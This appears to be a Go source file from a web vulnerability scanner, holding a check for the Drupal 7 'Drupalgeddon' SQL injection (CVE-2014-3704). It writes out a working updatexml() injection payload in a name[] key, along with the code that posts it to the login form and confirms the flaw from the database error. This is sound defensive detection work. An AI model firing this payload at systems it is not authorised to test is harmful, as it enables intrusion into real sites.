package apps

import (
	"bytes"
	"context"
	"fmt"
	"net/http"
	"net/url"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Drupalgeddon{}) }

const ruleDrupalgeddon = "app.drupal.cve-2014-3704"

// Drupalgeddon checks Drupal 7 for CVE-2014-3704 (7.0 to 7.31): the
// database layer expands an array argument's keys into SQL unescaped, and
// the login form passes name[] to a query, so a key carries SQL, without
// credentials (admin accounts, then code). Exploited within hours of the
// patch, at scale.
//
// On Drupal (its generator meta tag, X-Generator, or Drupal.settings),
// it posts the login form a name[] whose key is
// "0 or updatexml(0,concat(0x7e,(select a*b)),0)#": MySQL's XPath error,
// which Drupal 7 shows, carries the product the database computed. A
// read-only expression; no one signs in. Validated on 7.31 and 7.32 in
// test/labs/drupal7.
type Drupalgeddon struct{}

func (Drupalgeddon) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.drupalgeddon",
		Name: "Drupal 7 SQL injection, Drupalgeddon (CVE-2014-3704)",
		Description: "On Drupal, posts the login form a name[] key holding updatexml() over a SELECT computing a " +
			"product: the product in MySQL's error means array keys reach SQL. A read-only expression.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "drupal", "php", "sqli"},
		Rules:         []string{ruleDrupalgeddon},
	}
}

func (Drupalgeddon) Run(ctx context.Context, env *engine.Env) error {
	drupal := false
	for _, ex := range pages(env) {
		if bytes.Contains(ex.Body, []byte(`content="Drupal 7`)) || strings.HasPrefix(ex.Response.Header.Get("X-Generator"), "Drupal 7") ||
			bytes.Contains(ex.Body, []byte("Drupal.settings")) {
			drupal = true
			break
		}
	}
	if !drupal {
		return nil
	}
	a, b := airflowFactor(), airflowFactor()
	key := fmt.Sprintf("0 or updatexml(0,concat(0x7e,(select %d*%d)),0)#", a, b)
	form := url.Values{"name[" + key + "]": {"yawast"}, "name[0]": {"yawast"}, "pass": {"yawast"},
		"form_build_id": {""}, "form_id": {"user_login"}, "op": {"Log in"}}
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/", RawQuery: "q=user/login"}).String()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, strings.NewReader(form.Encode()))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	ex, err := env.HTTP.Do(req)
	want := "~" + strconv.FormatInt(a*b, 10)
	if err != nil || !bytes.Contains(ex.Body, []byte(want)) || !bytes.Contains(ex.Body, []byte("XPATH syntax error")) {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = "name[" + key + "]=yawast"
	ev.Highlight = want
	ev.Data = map[string]string{"shown": "MySQL's XPath error carried the product the SELECT in the name[] key computed"}
	env.Emit(finding.Finding{RuleID: ruleDrupalgeddon, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "name[]", ParameterIn: "body"},
		Evidence: ev})
	return nil
}
